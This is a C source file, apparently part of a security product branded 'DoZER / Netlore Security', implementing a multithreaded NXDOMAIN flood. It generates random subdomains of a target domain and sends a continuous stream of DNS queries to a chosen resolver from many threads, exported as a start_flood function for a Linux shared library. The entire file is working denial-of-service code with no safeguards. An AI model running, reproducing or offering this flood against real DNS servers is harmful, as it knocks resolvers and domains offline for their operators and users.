/*
 * NXDOMAIN Flood Engine — DoZER / Netlore Security
 * Raw UDP DNS flood: random subdomain queries to trigger NXDOMAIN handling.
 * POSIX only (pthread, Linux .so). No stdout during flood.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <signal.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <errno.h>
#include <time.h>

#define DNS_PORT 53
#define BUF_SIZE 512
#define SUBDOMAIN_LEN 12
#define LABEL_MAX 63

static volatile sig_atomic_t running = 1;

static void sigint_handler(int signum) {
    (void)signum;
    running = 0;
}

/* DNS name wire format: length byte + label bytes, then 0. */
static int encode_dns_name(unsigned char *out, const char *subdomain, const char *domain) {
    unsigned char *p = out;
    const char *s;
    size_t len;

    /* subdomain label (e.g. "a8sd7f1") */
    len = strlen(subdomain);
    if (len > LABEL_MAX) len = LABEL_MAX;
    *p++ = (unsigned char)len;
    memcpy(p, subdomain, len);
    p += len;

    /* domain labels (e.g. "example.com" -> 7 example 3 com) */
    s = domain;
    while (*s) {
        const char *label_end = s;
        while (*label_end && *label_end != '.') label_end++;
        len = (size_t)(label_end - s);
        if (len > LABEL_MAX) len = LABEL_MAX;
        *p++ = (unsigned char)len;
        memcpy(p, s, len);
        p += len;
        s = *label_end == '.' ? label_end + 1 : label_end;
        if (!*s) break;
    }
    *p++ = 0;
    return (int)(p - out);
}

/* Build minimal DNS query: header + QNAME + QTYPE A + QCLASS IN */
static int build_dns_query(unsigned char *buf, unsigned id, const char *subdomain, const char *domain) {
    unsigned char *p = buf;
    int qname_len;

    /* Header: ID, flags 0x0100 (RD=1), QDCOUNT=1, rest 0 */
    *p++ = (unsigned char)(id >> 8);
    *p++ = (unsigned char)(id & 0xff);
    *p++ = 0x01;
    *p++ = 0x00;
    *p++ = 0; *p++ = 1;  /* QDCOUNT = 1 */
    *p++ = 0; *p++ = 0;
    *p++ = 0; *p++ = 0;
    *p++ = 0; *p++ = 0;

    qname_len = encode_dns_name(p, subdomain, domain);
    p += qname_len;
    *p++ = 0; *p++ = 1;  /* QTYPE A */
    *p++ = 0; *p++ = 1;  /* QCLASS IN */

    return (int)(p - buf);
}

/* Random alphanumeric subdomain (a-z, 0-9), length 8..SUBDOMAIN_LEN. Uses rand_r for thread safety. */
static void random_subdomain(char *out, unsigned int *seed) {
    static const char alnum[] = "abcdefghijklmnopqrstuvwxyz0123456789";
    int len = 8 + (rand_r(seed) % (SUBDOMAIN_LEN - 8 + 1));
    int i;
    for (i = 0; i < len; i++)
        out[i] = alnum[rand_r(seed) % (sizeof(alnum) - 1)];
    out[len] = '\0';
}

typedef struct {
    struct in_addr server_ip;
    const char *domain;
    int thread_id;
    unsigned int rand_seed;
} worker_arg_t;

static void *worker_thread(void *arg) {
    worker_arg_t *w = (worker_arg_t *)arg;
    struct sockaddr_in dest;
    unsigned char buf[BUF_SIZE];
    char subdomain[SUBDOMAIN_LEN + 1];
    int fd;
    int len;
    int bufsz = 1024 * 1024;  /* 1MB send buffer */

    fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0)
        return NULL;

    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &bufsz, sizeof(bufsz));

    memset(&dest, 0, sizeof(dest));
    dest.sin_family = AF_INET;
    dest.sin_port = htons(DNS_PORT);
    dest.sin_addr = w->server_ip;

    while (running) {
        random_subdomain(subdomain, &w->rand_seed);
        len = build_dns_query(buf, (unsigned)rand_r(&w->rand_seed), subdomain, w->domain);
        sendto(fd, buf, (size_t)len, 0, (struct sockaddr *)&dest, sizeof(dest));
    }

    close(fd);
    return NULL;
}

/* Exported: start flood, block until SIGINT. domain and resolver_ip are NUL-terminated. */
void start_flood(const char *domain, const char *resolver_ip, int thread_count) {
    struct in_addr server_ip;
    pthread_t *threads;
    worker_arg_t *args;
    int i;

    if (!domain || !resolver_ip || thread_count < 1)
        return;

    if (inet_pton(AF_INET, resolver_ip, &server_ip) != 1)
        return;

    signal(SIGINT, sigint_handler);

    threads = (pthread_t *)malloc((size_t)thread_count * sizeof(pthread_t));
    args = (worker_arg_t *)malloc((size_t)thread_count * sizeof(worker_arg_t));
    if (!threads || !args) {
        free(threads);
        free(args);
        return;
    }
    for (i = 0; i < thread_count; i++) {
        args[i].server_ip = server_ip;
        args[i].domain = domain;
        args[i].thread_id = i;
        args[i].rand_seed = (unsigned int)(time(NULL) + i * 1103515245u);
        pthread_create(&threads[i], NULL, worker_thread, &args[i]);
    }

    for (i = 0; i < thread_count; i++)
        pthread_join(threads[i], NULL);

    free(threads);
    free(args);
}
